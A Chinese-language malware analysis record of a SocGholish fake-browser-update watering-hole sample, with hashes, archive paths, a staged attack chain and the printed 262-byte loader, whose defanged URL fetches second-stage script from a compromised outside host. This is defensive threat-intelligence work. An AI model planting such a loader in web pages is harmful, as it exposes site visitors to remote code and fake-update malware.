# [sample] SocGholish 水坑异步 `<script>` 注入加载器样本（8f896f3f）

* **攻击类型**：Web 受损站点水坑异步脚本注入（Fake Browser Update / IAB Loader） · 植入 `var ndsx = true` 极简 IIFE 异步加载外部脚本并动态下发假浏览器更新覆盖层
* **活跃时间与地区**：2026-03-02 首次捕获 · 面向常规浏览受损合法网站的访客；具体受害数量、波及地域与涉案金额未在原始样本档案中披露
* **涉事软件与样本**：
  * **诱饵样本文件名与体积**：`8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js`（JavaScript 脚本，体积 `262` 字节）
  * **恶意家族与情报标签**：`SocGholish-FakeUpdates`（MalwareBazaar 标签：`js, socgholish`）
  * **滥用被控子域与脚本路径**：`hxxps://editions[.]seattlemysterylovers[.]com/I8l9JljrHk9H60cUFvxRBFHrRwRLqxNHRq4MU025DklN6wA=`（同期孪生样本 `2f9e5ea0` 使用同一子域下不同随机路径）
  * **SHA-256**：`8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SocGholish-FakeUpdates_8f896f3f0b5f_8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SocGholish-FakeUpdates_8f896f3f0b5f3341.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：水坑站点植入极简 `ndsx` 异步注入器

* **行为序列与强迫交互**：
  1. 攻击者先行入侵合法网站前端资源或子域（本案使用 `editions[.]seattlemysterylovers[.]com`），向正常网页模板注入一段仅 `262` 字节的标志性 `SocGholish` 加载脚本。
  2. 访客正常访问受损站点时，浏览器无感加载该脚本，声明全局标志 `var ndsx = true;` 并立即执行匿名函数（IIFE）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（水坑加载器在页面后台静默执行）。

#### 阶段 2：动态插入异步 `<script>` 节点并按访客分流

* **行为序列与强迫交互**：
  1. IIFE 调用 `document.createElement('script')` 生成异步脚本节点（`async = 1`），将其 `src` 指向 `hxxps://editions[.]seattlemysterylovers[.]com/I8l9JljrHk9H60cUFvxRBFHrRwRLqxNHRq4MU025DklN6wA=`，并插在页面首个 `<script>` 标签之前执行。
  2. 服务端结合随机高熵路径与访客指纹过滤安全沙箱及爬虫（同日孪生样本 `2f9e5ea0` 亦轮换同一子域下的不同 Base64 样式路径），仅向真实目标浏览器返回二阶段渲染脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（`262` 字节本地样本不含任何 UI 文案）。

#### 阶段 3：远端假浏览器更新覆盖层与下游执行边界

* **行为序列与强迫交互**：
  1. 依据 `SocGholish`（FakeUpdates / TA569）家族既定攻击模式，远端脚本在满足条件后于当前网页动态渲染高仿真浏览器（Chrome/Edge/Firefox）紧急安全更新全屏覆盖页，诱导访客下载并运行恶意 `.js` 或 `.zip` 安装包，进而由 `wscript.exe` 执行植入后门并接入下游威胁生态。
  2. 静态边界说明：本地 `262` 字节 `.js` 实样仅负责 DOM 异步 `<script>` 注入，自身不包含任何假更新弹窗 HTML、文案或 `<input type="password">` 控件；完整覆盖层外观与下游更新文件取决于远端服务端的运行期响应。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（假更新覆盖层与二阶段脚本由被控子域远端动态下发，未包含在当前单文件样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **`var ndsx = true` 极简异步 `<script>` 注入结构**：
  * 本地 `262` 字节样本全文未混淆、零本地 UI 文本，借助常规 DOM 操作从被黑合法子域异步拉取二阶段逻辑（URL 已去活并省略长随机令牌）：
```javascript
var ndsx = true;
(function(c, v, t, k, o, d) {
    o = v.createElement(t);
    d = v.getElementsByTagName(t)[0];
    o.async = 1;
    o.src = k;
    d.parentNode.insertBefore(o, d);
})(window, document, 'script', 'hxxps://editions[.]seattlemysterylovers[.]com/<随机令牌路径>');
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 JS 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`SocGholish-FakeUpdates`；原始文件名 `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js`；标签 `js, socgholish`）
  * **SHA-256**：`8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SocGholish-FakeUpdates_8f896f3f0b5f_8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SocGholish-FakeUpdates_8f896f3f0b5f3341.js`
  * **本地历史归档样本路径**：[8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/8f896f3f0b5f3341/8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js)
